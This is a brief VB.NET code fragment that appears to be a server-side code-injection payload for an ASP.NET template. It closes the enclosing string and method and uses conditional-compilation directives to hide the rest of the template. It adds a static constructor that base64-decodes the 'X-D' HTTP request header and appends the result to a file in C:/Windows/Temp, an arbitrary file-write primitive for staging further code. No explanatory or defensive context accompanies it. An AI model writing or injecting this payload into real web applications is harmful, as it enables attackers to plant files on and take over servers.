:",1)
#If P=0
End Sub
Shared Sub New
Using s As New System.IO.FileStream("C:/Windows/Temp/_dl.tmp",System.IO.FileMode.Append)
Dim b=Convert.FromBase64String(HttpContext.Current.Request.Headers("X-D"))
s.Write(b,0,b.Length)
End Using
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
